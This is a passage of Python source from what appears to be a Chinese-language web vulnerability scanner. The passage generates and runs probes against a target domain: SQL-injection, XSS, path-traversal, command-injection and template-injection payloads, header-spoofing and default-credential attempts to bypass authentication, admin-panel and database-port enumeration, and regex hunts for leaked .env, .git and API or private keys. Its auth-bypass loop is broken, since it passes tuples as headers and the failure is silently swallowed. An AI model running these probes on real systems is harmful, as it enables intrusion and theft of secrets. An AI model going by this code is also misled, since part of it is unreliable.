                leak_lines.append(f'    echo "  [+] 测试: {l["path"]}"; curl -s -o /dev/null -w "%{{http_code}}" "$BASE_URL/{l["path"]}" | xargs -I{{}} echo "    状态: {{}}"')

        else:

            leak_lines.append('    echo "  [+] 测试: .git/config"; curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/.git/config" | xargs -I{} echo "    状态: {}"')

        leak_loop = "\n".join(leak_lines)



        db_lines = []

        if db_services:

            for d in db_services[:8]:

                if d.get("port"):

                    db_lines.append(f'    echo "  [+] 端口: {d.get("port")} ({d.get("type", "Unknown")})"; nc -z -w2 "$TARGET" {d.get("port")} 2>/dev/null && echo "    开放" || echo "    关闭"')

        else:

            db_lines.append('    echo "  [+] 端口: 3306 (MySQL)"; nc -z -w2 "$TARGET" 3306 2>/dev/null && echo "    开放" || echo "    关闭"')

        db_loop = "\n".join(db_lines)



        bash_lines = [

            '#!/bin/bash',

            '# ================================================================================',

            '# 灴螃蟹 - 快速漏洞验证脚本',

            f'# 目标: {self.domain}',

            f'# 生成时间: {datetime.now().isoformat()}',

            '# ================================================================================',

            '',

            f'TARGET="{self.domain}"',

            'BASE_URL="http://$TARGET"',

            '',

            'echo "================================================================================"',

            'echo "  灴螃蟹快速漏洞验证脚本"',

            'echo "  目标: $TARGET"',

            'echo "================================================================================"',

            '',

            '# -- 模块1: 错误响应探测 --',

            'echo ""',

            'echo "【模块1】错误响应反向探测"',

            'echo "--------------------------------------------------------------------------------"',

            'echo "[+] SQL注入错误触发..."',

            'curl -s "$BASE_URL/?test=%27" | grep -iE "sql|mysql|postgresql|oracle|syntax|unclosed" && echo "  [!!!] 发现SQL注入错误特征" || echo "  [-] 未触发SQL错误"',

            '',

            'echo ""',

            'echo "[+] XSS反射测试..."',

            'curl -s "$BASE_URL/?test=%3Cscript%3Ealert(1)%3C%2Fscript%3E" | grep -i "<script>" && echo "  [!!!] 发现XSS反射" || echo "  [-] 未反射XSS payload"',

            '',

            'echo ""',

            'echo "[+] 路径遍历测试..."',

            'curl -s "$BASE_URL/?test=../../../etc/passwd" | grep -iE "root:|bin:|daemon:|nologin" && echo "  [!!!] 发现路径遍历" || echo "  [-] 未读取系统文件"',

            '',

            'echo ""',

            'echo "[+] 命令注入测试..."',

            'curl -s "$BASE_URL/?test=;id" | grep -iE "uid=|gid=|groups=" && echo "  [!!!] 发现命令注入" || echo "  [-] 未执行系统命令"',

            '',

            'echo ""',

            'echo "[+] 模板注入测试..."',

            'curl -s "$BASE_URL/?test=%7B%7B7*7%7D%7D" | grep "49" && echo "  [!!!] 发现模板注入" || echo "  [-] 未触发模板执行"',

            '',

            '# -- 模块2: 权限探测 --',

            'echo ""',

            'echo "【模块2】权限探测"',

            'echo "--------------------------------------------------------------------------------"',

            'echo "[+] Header绕过测试 /admin ..."',

            'curl -s -o /dev/null -w "X-Original-URL: %{http_code}\n" -H "X-Original-URL: /admin" "$BASE_URL/"',

            'curl -s -o /dev/null -w "X-Forwarded-For: %{http_code}\n" -H "X-Forwarded-For: 127.0.0.1" "$BASE_URL/admin"',

            'curl -s -o /dev/null -w "X-Real-IP: %{http_code}\n" -H "X-Real-IP: 127.0.0.1" "$BASE_URL/admin"',

            '',

            '# -- 模块3: 后台探测 --',

            'echo ""',

            'echo "【模块3】后台探测"',

            'echo "--------------------------------------------------------------------------------"',

            admin_loop,

            '',

            '# -- 模块4: 数据库探测 --',

            'echo ""',

            'echo "【模块4】数据库探测"',

            'echo "--------------------------------------------------------------------------------"',

            'echo "[+] 数据库端口扫描..."',

            db_loop,

            '',

            'echo ""',

            'echo "[+] 数据库管理界面探测..."',

            'curl -s -o /dev/null -w "phpMyAdmin: %{http_code}\n" "$BASE_URL/phpmyadmin"',

            'curl -s -o /dev/null -w "pgAdmin: %{http_code}\n" "$BASE_URL/pgadmin"',

            'curl -s -o /dev/null -w "Mongo Express: %{http_code}\n" "$BASE_URL/mongo"',

            'curl -s -o /dev/null -w "Redis Admin: %{http_code}\n" "$BASE_URL/redis"',

            '',

            '# -- 模块5: 逆向探测 --',

            'echo ""',

            'echo "【模块5】逆向探测"',

            'echo "--------------------------------------------------------------------------------"',

            'echo "[+] 源码泄露探测..."',

            leak_loop,

            '',

            'echo ""',

            'echo "[+] SourceMap探测..."',

            'curl -s -o /dev/null -w "main.js.map: %{http_code}\n" "$BASE_URL/main.js.map"',

            'curl -s -o /dev/null -w "app.js.map: %{http_code}\n" "$BASE_URL/app.js.map"',

            'curl -s -o /dev/null -w "bundle.js.map: %{http_code}\n" "$BASE_URL/bundle.js.map"',

            '',

            'echo ""',

            'echo "[+] 调试接口探测..."',

            'curl -s -o /dev/null -w "phpinfo.php: %{http_code}\n" "$BASE_URL/phpinfo.php"',

            'curl -s -o /dev/null -w "actuator: %{http_code}\n" "$BASE_URL/actuator"',

            'curl -s -o /dev/null -w "trace.axd: %{http_code}\n" "$BASE_URL/trace.axd"',

            '',

            'echo ""',

            'echo "[+] 备份文件探测..."',

            'curl -s -o /dev/null -w "index.php.bak: %{http_code}\n" "$BASE_URL/index.php.bak"',

            'curl -s -o /dev/null -w "config.php~: %{http_code}\n" "$BASE_URL/config.php~"',

            'curl -s -o /dev/null -w ".env.save: %{http_code}\n" "$BASE_URL/.env.save"',

            '',

            'echo ""',

            'echo "[+] JS硬编码密钥探测..."',

            'JS_URLS=$(curl -s "$BASE_URL" | grep -oE \'src="[^"]+\.js[^"]*"\' | sed \'s/src="//g\' | sed \'s/"//g\' | head -5)',

            'for js in $JS_URLS; do',

            '    if [[ $js == http* ]]; then',

            '        JS_URL="$js"',

            '    elif [[ $js == /* ]]; then',

            '        JS_URL="$BASE_URL$js"',

            '    else',

            '        JS_URL="$BASE_URL/$js"',

            '    fi',

            '    echo "  检查: $JS_URL"',

            '    curl -s "$JS_URL" | grep -iE "api[_-]?key|secret[_-]?key|AKIA|AIza|sk_live_" && echo "    [!!!] 发现硬编码密钥" || echo "    [-] 未发现"',

            'done',

            '',

            'echo ""',

            'echo "================================================================================"',

            'echo "[+] 快速验证完成"',

            'echo "================================================================================"',

            ''

        ]

        bash_content = "\n".join(bash_lines)



        try:

            with open(bash_script, 'w', encoding='utf-8') as f:

                f.write(bash_content)

            self._log(f"Bash验证脚本已生成: {bash_script}")

        except Exception as e:

            self._log(f"生成Bash脚本失败: {e}", "ERROR")



        # 4. 生成独立逆向探测脚本

        if reverse_data.get("total_found", 0) > 0:

            reverse_script = os.path.join(scripts_dir, f"reverse_probe_{self.domain}_{timestamp}.py")

            rp_leaks = repr([l["path"] for l in reverse_data.get("source_leaks", [])])

            rp_maps = repr([m["path"] for m in reverse_data.get("source_maps", [])])

            rp_debugs = repr([d["path"] for d in reverse_data.get("debug_interfaces", [])])

            rp_backups = repr([b["path"] for b in reverse_data.get("backup_files", [])])



            rev_lines = [

                '#!/usr/bin/env python3',

                '# -*- coding: utf-8 -*-',

                '"""',

                '灴螃蟹 - 逆向探测专用脚本',

                f'目标: {self.domain}',

                f'生成时间: {datetime.now().isoformat()}',

                '功能: 源码泄露、SourceMap、二进制文件、调试接口、备份文件、JS密钥探测',

                '"""',

                '',

                'import requests',

                'import re',

                'import sys',

                'from concurrent.futures import ThreadPoolExecutor, as_completed',

                '',

                'requests.packages.urllib3.disable_warnings()',

                '',

                f'TARGET = "{self.domain}"',

                'BASE_URL = "http://" + TARGET',

                '',

                'session = requests.Session()',

                'session.verify = False',

                'session.timeout = 8',

                '',

                f'SOURCE_LEAKS = {rp_leaks}',

                f'SOURCE_MAPS = {rp_maps}',

                f'DEBUG_PATHS = {rp_debugs}',

                f'BACKUP_PATHS = {rp_backups}',

                '',

                'JS_SECRET_PATTERNS = {',
                '    "api_key": r"api[_\\-]?key\\s*[:=]\\s*[\'\\"]?[a-zA-Z0-9_-]{16,}",',
                '    "secret_key": r"secret[_\\-]?key\\s*[:=]\\s*[\'\\"]?[a-zA-Z0-9_-]{16,}",',
                '    "access_key": r"access[_\\-]?key\\s*[:=]\\s*[\'\\"]?[a-zA-Z0-9_-]{16,}",',
                '    "aws_key": r"AKIA[0-9A-Z]{16}",',
                '    "firebase": r"AIza[0-9A-Za-z_-]{35}",',
                '    "stripe_live": r"sk_live_[0-9a-zA-Z]{24,}",',
                '    "private_key": r"-----BEGIN (?:RSA |DSA |EC )?PRIVATE KEY-----",',
                '}',

                '',

                'def probe_path(path, category="未知"):',

                '    url = f"{BASE_URL}/{path}"',

                '    try:',

                '        resp = session.get(url, allow_redirects=False)',

                '        if resp.status_code == 200 and len(resp.text) > 0:',

                '            print(f"  [!!!] 发现{category}: {path} ({len(resp.text)} bytes)")',

                '            return True',

                '        elif resp.status_code in [401, 403]:',

                '            print(f"  [!] 受限{category}: {path} (HTTP {resp.status_code})")',

                '            return True',

                '    except Exception as e:',

                '        print(f"  [-] {path} 请求失败: {e}")',

                '    return False',

                '',

                'def probe_js_secrets(js_url):',

                '    try:',

                '        resp = session.get(js_url)',

                '        text = resp.text',

                '        found = False',

                '        for name, pattern in JS_SECRET_PATTERNS.items():',

                '            matches = re.findall(pattern, text, re.IGNORECASE)',

                '            if matches:',

                '                print(f"  [!!!] JS中发现 {name} ({len(matches)}处): {js_url}")',

                '                for m in matches[:2]:',

                '                    print(f"      样本: {str(m)[:60]}")',

                '                found = True',

                '        return found',

                '    except Exception as e:',

                '        print(f"  [-] JS分析失败 {js_url}: {e}")',

                '    return False',

                '',

                'def main():',

                '    print("="*70)',

                '    print(f"灴螃蟹逆向探测脚本 - {TARGET}")',

                '    print("="*70)',

                '    print("\n[+] 源码泄露探测")',

                '    paths = SOURCE_LEAKS or [".git/config", ".env", "web.config", "config.php", "wp-config.php"]',

                '    for p in paths:',

                '        probe_path(p, "源码泄露")',

                '    print("\n[+] SourceMap探测")',

                '    maps = SOURCE_MAPS or ["main.js.map", "app.js.map", "bundle.js.map"]',

                '    for m in maps:',

                '        probe_path(m, "SourceMap")',

                '    print("\n[+] 调试接口探测")',

                '    debugs = DEBUG_PATHS or ["phpinfo.php", "actuator", "debug", "trace.axd", "_profiler"]',

                '    for d in debugs:',

                '        probe_path(d, "调试接口")',

                '    print("\n[+] 备份文件探测")',

                '    backups = BACKUP_PATHS or ["index.php.bak", "config.php~", ".env.save", "backup.sql"]',

                '    for b in backups:',

                '        probe_path(b, "备份文件")',

                '    print("\n[+] JS硬编码密钥探测")',

                '    try:',

                '        main_resp = session.get(BASE_URL)',

                '        js_files = re.findall(r"src=[\'\"]([^\'\"]+\.js[^\'\"]*)[\'\"]", main_resp.text)',

                '        for js_path in js_files[:10]:',

                '            if js_path.startswith("http"):',

                '                js_url = js_path',

                '            elif js_path.startswith("/"):',

                '                js_url = f"{BASE_URL}{js_path}"',

                '            else:',

                '                js_url = f"{BASE_URL}/{js_path}"',

                '            probe_js_secrets(js_url)',

                '    except Exception as e:',

                '        print(f"[-] 主页请求失败: {e}")',

                '    print("\n" + "="*70)',

                '    print("[+] 逆向探测完成")',

                '    print("="*70)',

                '',

                'if __name__ == "__main__":',

                '    main()',

                ''

            ]

            reverse_content = "\n".join(rev_lines)



            try:

                with open(reverse_script, 'w', encoding='utf-8') as f:

                    f.write(reverse_content)

                self._log(f"逆向探测脚本已生成: {reverse_script}")

            except Exception as e:

                self._log(f"生成逆向脚本失败: {e}", "ERROR")



    def auth_bypass_scan(self):

        """权限探测 - 检测未授权访问和权限绕过"""

        self._log("开始权限探测...")

        if self.is_stopped():

            return

        

        http_info = self.results.get("http_info", {})

        if not http_info:

            return

        

        scheme = next(iter(http_info))

        base_url = f"{scheme}://{self.domain}"

        

        # 需要认证才能访问的敏感端点

        protected_endpoints = [

            "/admin", "/administrator", "/manage", "/management",

            "/dashboard", "/control", "/panel", "/console",

            "/api/users", "/api/admin", "/api/config",

            "/settings", "/configuration", "/system",

            "/wp-admin", "/wp-login", "/phpmyadmin",

            "/jmx-console", "/manager/html", "/host-manager",

            "/solr", "/elasticsearch", "/kibana",

            "/actuator", "/actuator/env", "/actuator/health",

            "/swagger-ui.html", "/api-docs", "/v2/api-docs",

            "/.env", "/config.json", "/settings.php",
            "/user/profile", "/account", "/member/center",
            "/upload", "/download", "/file/manager",
            "/backup", "/restore", "/database",
            "/debug", "/test", "/dev",
        ]
        
        # Header绕过（元组形式：(名称, 值)）
        bypass_headers = [
            ("X-Original-URL", "/admin"),
            ("X-Rewrite-URL", "/admin"),
            ("X-Forwarded-For", "127.0.0.1"),
            ("X-Real-IP", "127.0.0.1"),
            ("X-Remote-IP", "127.0.0.1"),
            ("X-Client-IP", "127.0.0.1"),
            ("X-Originating-IP", "127.0.0.1"),
            ("X-Custom-IP-Authorization", "127.0.0.1"),
            ("Client-IP", "127.0.0.1"),
            ("X-Forwarded-Host", "localhost"),
            ("X-HTTP-Host-Override", "localhost"),
            ("Host", "localhost"),
            ("X-Remote-User", "admin"),
            ("X-Proxy-User-Ip", "127.0.0.1"),
            ("X-Forwarded-By", "127.0.0.1"),
            ("X-Forwarded-For-Original", "127.0.0.1"),
            ("X-Forwarded", "127.0.0.1"),
            ("Forwarded-For", "127.0.0.1"),
            ("X-Forwarded-Server", "localhost"),
            ("X-Forwarded-Proto", "https"),
            ("X-Admin", "true"),
            ("X-Auth-User", "admin"),
            ("X-Auth-Token", "admin"),
            ("Authorization", "Basic YWRtaW46YWRtaW4="),
        ]
        
        # 路径后缀绕过
        path_bypass_suffixes = [
            "/", "//", "/.", "/./",
            "/..;/", "/.;/",
            "%20", "%09",
            ".json", ".xml", ".html", ".txt",
            "?debug=true", "?admin=1",
            "#",
        ]
        
        # HTTP方法绕过
        bypass_methods = ["POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS"]
        


        

        found_issues = []

        

        for endpoint in protected_endpoints:

            if self.is_stopped():

                break

            try:

                url = f"{base_url}{endpoint}"

                resp = self.session.get(url, timeout=8, allow_redirects=False)

                

                # 直接可访问（200 OK）

                if resp.status_code == 200:

                    found_issues.append({

                        "type": "Unauthorized Access",

                        "severity": "高危",

                        "cvss": 7.5,

                        "detail": f"敏感端点无需认证即可访问: {endpoint}",

                        "url": url,

                        "proof": f"HTTP 200 - 直接访问成功"

                    })

                    self._log(f"[!] 发现未授权访问: {endpoint}", "WARN")

                

                # 403/401 尝试绕过

                elif resp.status_code in [401, 403]:

                    for bypass_header in bypass_headers:

                        if self.is_stopped():

                            break

                        try:

                            bypass_resp = self.session.get(url, headers=bypass_header, timeout=8, allow_redirects=False)

                            if bypass_resp.status_code == 200:

                                found_issues.append({

                                    "type": "Authentication Bypass",

                                    "severity": "超高危",

                                    "cvss": 9.0,

                                    "detail": f"通过Header绕过认证访问 {endpoint}",

                                    "url": url,

                                    "proof": f"使用Header {bypass_header} 成功绕过"

                                })

                                self._log(f"[!] 发现权限绕过: {endpoint} via {list(bypass_header.keys())[0]}", "WARN")

                                break

                        except:

                            pass

                            

            except Exception:

                pass

        

        # 添加发现的漏洞

        for issue in found_issues:

            if not any(v["type"] == issue["type"] and v["url"] == issue["url"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(issue)

        

        self.results["auth_scan"] = {

            "endpoints_tested": len(protected_endpoints),

            "issues_found": len(found_issues)

        }

        self._log(f"权限探测完成，测试了 {len(protected_endpoints)} 个端点，发现 {len(found_issues)} 个问题")



    def admin_panel_scan(self):

        """后台探测 - 探测后台管理面板"""

        self._log("开始后台管理面板探测...")

        if self.is_stopped():

            return

        

        http_info = self.results.get("http_info", {})

        if not http_info:

            return

        

        scheme = next(iter(http_info))

        base_url = f"{scheme}://{self.domain}"

        

        admin_paths = [

            "/admin", "/administrator", "/admin1", "/admin2",

            "/admin3", "/admin4", "/admin5", "/usuarios",

            "/usuario", "/moderator", "/webadmin", "/adminarea",

            "/bb-admin", "/adminLogin", "/admin_area", "/panel-administracion",

            "/instadmin", "/memberadmin", "/administratorlogin",

            "/adm", "/admin/account.php", "/admin/index.php",

            "/admin/login.php", "/admin/admin.php", "/admin_area/admin.php",

            "/admin_area/login.php", "/siteadmin", "/sysadmin",

            "/cPanel", "/cpanel", "/webadmin", "/wp-admin",

            "/wp-login.php", "/admin/login", "/admin/logins",

            "/admin/account", "/admin/signin", "/admin/sign_in",

            "/login", "/login.php", "/logins", "/signin",

            "/sign_in", "/admin/signin.php", "/admin_area/index.php",

            "/admin_area/login.html", "/admin_area/index.html",

            "/bb-admin/index.php", "/bb-admin/login.php",

            "/admincontrol", "/admincontrol.php", "/admincontrol.html",

            "/adminpanel.php", "/adminpanel.html", "/adminpanel",

            "/webadmin/index.html", "/webadmin/login.html",

            "/webadmin/admin.html", "/webadmin/index.php",

            "/webadmin/login.php", "/webadmin/admin.php",

            "/admin_login", "/admin-login", "/admin_login.php",

            "/admin-login.php", "/admin_login.html", "/admin-login.html",

            "/manager", "/manager.php", "/manager.html",

            "/cms", "/cms.php", "/cms/login", "/cms/admin",

            "/manage", "/manage.php", "/manage.html",

            "/management", "/management.php", "/management.html",

            "/backend", "/backend.php", "/backend/admin",

            "/control", "/control.php", "/control.html",

            "/controlpanel", "/controlpanel.php", "/controlpanel.html",

            "/admincp", "/admincp.php", "/admincp.html",

            "/modcp", "/modcp.php", "/modcp.html",

            "/usercp", "/usercp.php", "/usercp.html",

            "/portal", "/portal.php", "/portal/admin",

            "/member", "/member.php", "/member/admin",

            "/members", "/members.php", "/members/admin",

            "/account", "/account.php", "/account/admin",

            "/accounts", "/accounts.php", "/accounts/admin",

            "/maintenance", "/maintenance.php", "/maintain",

            "/webmaster", "/webmaster.php", "/webmaster.html",

            "/root", "/root.php", "/root.html",

            "/superuser", "/superuser.php", "/superuser.html",

            "/supervisor", "/supervisor.php", "/supervisor.html",

            "/phpmyadmin", "/pma", "/myadmin", "/mysql",

            "/sqladmin", "/sql-admin", "/databaseadmin",

            "/dbadmin", "/db-admin", "/adminer",

            "/phpPgAdmin", "/phppgadmin", "/postgres",

            "/mongo", "/mongoexpress", "/rockmongo",

            "/redis", "/phpredisadmin", "/redisadmin",

            "/elasticsearch", "/kibana", "/logstash",

            "/grafana", "/prometheus", "/zabbix",

            "/nagios", "/cacti", "/munin",

            "/jenkins", "/hudson", "/gitlab",

            "/github", "/bitbucket", "/stash",

            "/jira", "/confluence", "/wiki",

            "/redmine", "/trac", "/bugzilla",

            "/awstats", "/webalizer", "/phpstats",

            "/plesk", "/plesk-stat", "/webmin",

            "/vhm", "/virtualmin", "/usermin",

            "/cpanel", "/whm", "/webhost",

        ]

        

        found_panels = []

        

        def check_admin(path):

            if self.is_stopped():

                return None

            try:

                url = f"{base_url}{path}"

                resp = self.session.get(url, timeout=8, allow_redirects=False)

                

                if resp.status_code in [200, 301, 302, 401, 403]:

                    # 检查是否是登录页面

                    title = self._extract_title(resp.text)

                    login_keywords = ["login", "admin", "sign in", "signin", "log in", "login", "密码", "登录", "管理", "后台"]

                    is_login_page = any(kw.lower() in title.lower() or kw.lower() in resp.text.lower()[:1000] for kw in login_keywords)

                    

                    return {

                        "path": path,

                        "url": url,

                        "status": resp.status_code,

                        "title": title,

                        "is_login_page": is_login_page,

                        "size": len(resp.text)

                    }

            except:

                pass

            return None

        

        with ThreadPoolExecutor(max_workers=30) as executor:

            futures = {executor.submit(check_admin, p): p for p in admin_paths}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    found_panels.append(result)

                    status_msg = f"发现后台: {result['path']} (状态:{result['status']})"

                    if result['is_login_page']:

                        status_msg += " [登录页面]"

                        # 添加漏洞

                        vuln = {

                            "type": "Exposed Admin Panel",

                            "severity": "高危" if result['status'] == 200 else "中危",

                            "cvss": 7.5 if result['status'] == 200 else 5.0,

                            "detail": f"发现暴露的后台管理面板: {result['path']}",

                            "url": result["url"],

                            "proof": f"HTTP {result['status']} - 标题: {result['title']}"

                        }

                        if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                            self._add_vulnerability(vuln)

                    self._log(status_msg, "WARN" if result['status'] == 200 else "INFO")

        

        self.results["admin_panels"] = found_panels

        self._log(f"后台探测完成，发现 {len(found_panels)} 个管理面板")



    def database_probe(self):

        """数据库探测 - 探测数据库类型、端口、信息"""

        self._log("开始数据库探测...")

        if self.is_stopped():

            return

        

        ip = self.results.get("ip")

        if not ip:

            self._log("无IP信息，跳过数据库探测", "WARN")

            return

        

        # 数据库端口扫描

        db_ports = {

            3306: "MySQL",

            3307: "MySQL (Alt)",

            5432: "PostgreSQL",

            1433: "MSSQL",

            1521: "Oracle",

            27017: "MongoDB",

            27018: "MongoDB (Shard)",

            6379: "Redis",

            5984: "CouchDB",

            5986: "CouchDB (HTTPS)",

            9200: "Elasticsearch",

            9300: "Elasticsearch (Transport)",

            11211: "Memcached",

            50000: "SAP HANA",

            3050: "Firebird",

            5433: "PostgreSQL (Alt)",

            7474: "Neo4j",

            8529: "ArangoDB",

            9042: "Cassandra",

            9160: "Cassandra (Thrift)",

            2181: "ZooKeeper",

            9092: "Kafka",

            4222: "NATS",

            5682: "RabbitMQ",

            15672: "RabbitMQ (Mgmt)",

        }

        

        found_dbs = []

        

        def check_db_port(port, db_name):

            if self.is_stopped():

                return None

            try:

                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

                sock.settimeout(3)

                result = sock.connect_ex((ip, port))

                sock.close()

                if result == 0:

                    # 尝试获取banner

                    banner = self._get_banner(ip, port, timeout=3)

                    return {

                        "port": port,

                        "type": db_name,

                        "banner": banner,

                        "ip": ip

                    }

            except:

                pass

            return None

        

        with ThreadPoolExecutor(max_workers=20) as executor:

            futures = {executor.submit(check_db_port, port, name): port for port, name in db_ports.items()}

            for future in as_completed(futures):

                result = future.result()

                if result:

                    found_dbs.append(result)

                    self._log(f"[!] 发现数据库服务: {result['type']} 端口:{result['port']}", "WARN")

        

        # 添加漏洞

        for db in found_dbs:

            vuln = {

                "type": "Exposed Database Service",

                "severity": "高危",

                "cvss": 7.5,

                "detail": f"数据库 {db['type']} 暴露在公网端口 {db['port']}",

                "url": f"{ip}:{db['port']}",

                "proof": f"端口开放，Banner: {db['banner'][:100] if db['banner'] else 'N/A'}"

            }

            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(vuln)

        

        # HTTP层数据库错误探测

        http_info = self.results.get("http_info", {})

        if http_info:

            scheme = next(iter(http_info))

            base_url = f"{scheme}://{self.domain}"

            

            # 探测数据库类型相关的路径

            db_probe_paths = [

                "/phpmyadmin", "/pma", "/myadmin", "/mysql",

                "/pgadmin", "/phppgadmin", "/postgresql",

                "/sqlserver", "/mssql", "/ms-sql",

                "/oracle", "/ora", "/plsql",

                "/mongo", "/mongodb", "/mongoexpress",

                "/redis", "/phpredisadmin",

                "/elasticsearch", "/kibana", "/cerebro",

                "/adminer.php", "/adminer",

            ]

            

            for path in db_probe_paths:

                if self.is_stopped():

                    break

                try:

                    url = f"{base_url}{path}"

                    resp = self.session.get(url, timeout=8, allow_redirects=False)

                    if resp.status_code in [200, 401]:

                        db_type = "Unknown"

                        if "phpmyadmin" in path or "mysql" in path or "pma" in path:

                            db_type = "MySQL"

                        elif "pgadmin" in path or "postgresql" in path:

                            db_type = "PostgreSQL"

                        elif "mssql" in path or "sqlserver" in path:

                            db_type = "MSSQL"

                        elif "oracle" in path:

                            db_type = "Oracle"

                        elif "mongo" in path:

                            db_type = "MongoDB"

                        elif "redis" in path:

                            db_type = "Redis"

                        elif "elasticsearch" in path or "kibana" in path:

                            db_type = "Elasticsearch"

                        

                        found_dbs.append({

                            "port": None,

                            "type": db_type,

                            "management_url": url,

                            "status": resp.status_code

                        })

                        self._log(f"[!] 发现数据库管理界面: {path} ({db_type})", "WARN")

                        

                        vuln = {

                            "type": "Exposed Database Management Interface",

                            "severity": "高危",

                            "cvss": 7.5,

                            "detail": f"发现暴露的数据库管理界面: {path} ({db_type})",

                            "url": url,

                            "proof": f"HTTP {resp.status_code}"

                        }

                        if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                            self._add_vulnerability(vuln)

                except:

                    pass

        

        self.results["database_services"] = found_dbs

        self._log(f"数据库探测完成，发现 {len(found_dbs)} 个数据库服务")



    def reverse_probe(self):

        """逆向探测 - 检测源码泄露、二进制文件、调试信息、前端映射等"""

        self._log("开始逆向探测（源码泄露、二进制文件、调试信息）...")

        if self.is_stopped():

            return



        http_info = self.results.get("http_info", {})

        if not http_info:

            self._log("无HTTP信息，跳过逆向探测", "WARN")

            return



        scheme = next(iter(http_info))

        base_url = f"{scheme}://{self.domain}"



        # 1. 源码泄露路径探测

        source_leak_paths = [

            ".git/config", ".git/HEAD", ".git/index", ".git/logs/HEAD",

            ".git/ORIG_HEAD", ".git/FETCH_HEAD", ".git/HEAD",

            ".svn/entries", ".svn/wc.db", ".svn/all-wcprops",

            ".hg/store/00changelog.i", ".hg/store/00manifest.i",

            ".DS_Store", "Thumbs.db", "desktop.ini",

            ".idea", ".vscode", ".project", ".classpath",

            ".settings", ".metadata", ".gradle",

            "node_modules", "bower_components", "vendor",

            "composer.lock", "yarn.lock", "package-lock.json",

            "Gemfile.lock", "Pipfile.lock", "poetry.lock",

            "requirements.txt", "setup.py", "setup.cfg",

            ".github/workflows", ".gitlab-ci.yml", ".travis.yml",

            ".circleci", "Jenkinsfile", "Dockerfile",

            "docker-compose.yml", "docker-compose.yaml",

            ".env", ".env.local", ".env.production", ".env.development",

            ".env.staging", ".env.test", ".env.example",

            "web.config", "application.ini", "settings.py",

            "local_settings.py", "config.py", "configuration.php",

            "wp-config.php", "wp-config.bak", "wp-config.php~",

            "database.php", "db.php", "connection.php",

            "config.ini", "config.json", "config.xml", "config.yaml",

            "appsettings.json", "appsettings.Development.json",

            "secrets.json", "key.json", "credentials.json",

            ".htaccess", ".htpasswd", ".user.ini", "php.ini",

            "httpd.conf", "nginx.conf", "lighttpd.conf",

            "server.xml", "context.xml", "web.xml",

            "struts.xml", "hibernate.cfg.xml",

            "applicationContext.xml", "dispatcher-servlet.xml",

            "routes.rb", "config.ru", "Rakefile", "Capfile",

            "webpack.config.js", "vite.config.js", "rollup.config.js",

            "next.config.js", "nuxt.config.js", "vue.config.js",

            "angular.json", "tsconfig.json", ".babelrc",

            ".eslintrc", ".prettierrc", ".stylelintrc",

            ".editorconfig", ".gitignore", ".gitattributes",

            "sonar-project.properties", ".codecov.yml",

        ]



        # 2. 前端Source Map文件探测

        map_paths = [

            "main.js.map", "app.js.map", "bundle.js.map", "vendor.js.map",

            "chunk.js.map", "runtime.js.map", "polyfills.js.map",

            "styles.css.map", "main.css.map", "app.css.map",

            "index.js.map", "common.js.map", "shared.js.map",

            "scripts.js.map", "modern.js.map", "legacy.js.map",

            "static/js/main.js.map", "static/js/app.js.map",

            "assets/js/main.js.map", "assets/js/app.js.map",

            "js/main.js.map", "js/app.js.map", "js/bundle.js.map",

            "dist/main.js.map", "dist/app.js.map", "dist/bundle.js.map",

            "build/main.js.map", "build/app.js.map", "build/bundle.js.map",

            "src/main.js.map", "src/app.js.map", "src/index.js.map",

            "js/chunk-vendors.js.map", "js/app.{}.js.map",

        ]



        # 3. 二进制/编译文件泄露

        binary_paths = [

            "app.jar", "application.jar", "ROOT.jar", "webapp.jar",

            "app.war", "application.war", "ROOT.war", "webapp.war",

            "app.ear", "application.ear", "app.rar", "app.zip",

            "app.tar.gz", "app.tgz", "app.tar.bz2", "app.tar.xz",

            "app.dll", "app.so", "app.dylib", "app.o", "app.obj",

            "app.pdb", "app.lib", "app.a", "app.exe",

            "app.apk", "app.ipa", "app.xap", "app.xpi",

            "classes.jar", "libs.jar", "lib.jar",

            "target/classes", "target/test-classes",

            "build/classes", "build/libs", "build/outputs",

            "bin/Debug", "bin/Release", "obj/Debug", "obj/Release",

            "Debug/app.exe", "Release/app.exe",

            "Debug/app.dll", "Release/app.dll",

            "*.class", "*.jar", "*.war", "*.ear",

            "WEB-INF/classes", "WEB-INF/lib", "META-INF",

        ]



        # 4. 调试接口和开发工具

        debug_paths = [

            "debug", "debugger", "debug/console", "debug/vars",

            "__debug__", ".debug", "dev", "development",

            "test", "testing", "__test__", "__tests__",

            "console", "console.log", "console.error",

            "trace", "trace.axd", "trace.axd", "trace.axd",

            "elmah.axd", "elmah", "errors", "error.log",

            "log", "logs", "logfile", "log.txt", "access.log",

            "debug.log", "error.log", "info.log", "warn.log",

            "phpinfo.php", "info.php", "phpinfo", "_profiler",

            "_profiler/phpinfo", "app_dev.php", "app_test.php",

            "symfony/profiler", "django-admin", "admin/doc",

            "rails/info", "rails/info/properties", "rails/info/routes",

            "spring-boot-starter", "actuator", "actuator/health",

            "actuator/info", "actuator/metrics", "actuator/env",

            "actuator/beans", "actuator/configprops", "actuator/threaddump",

            "actuator/heapdump", "actuator/loggers", "actuator/mappings",

            "actuator/scheduledtasks", "actuator/httptrace",

            "actuator/auditevents", "actuator/conditions",

            ".well-known/acme-challenge", "api/swagger-ui.html",

            "swagger-ui.html", "api-docs", "v2/api-docs", "v3/api-docs",

            "swagger.json", "swagger.yaml", "swagger.yml",

            "api/swagger.json", "api/swagger.yaml", "api/swagger.yml",

            "graphql", "graphiql", "playground", "altair",

            "api/graphql", "api/graphiql", "api/playground",

        ]



        # 5. 内部注释和备份文件

        backup_paths = [

            "~", ".bak", ".backup", ".old", ".orig", ".save",

            ".swp", ".swo", ".tmp", ".temp", ".copy",

            ".201", ".202", ".2023", ".2024", ".2025",

            "copy", "backup", "bak", "old", "new",

            "1", "2", "3", "_1", "_2", "_old", "_bak",

            "index.html~", "index.php~", "index.jsp~",

            "default.html~", "default.php~", "default.asp~",

        ]



        found_leaks = []

        found_maps = []

        found_binaries = []

        found_debug = []

        found_backups = []



        def check_path(path, category="leak"):

            if self.is_stopped():

                return None

            try:

                url = f"{base_url}/{path}" if not path.startswith("/") else f"{base_url}{path}"

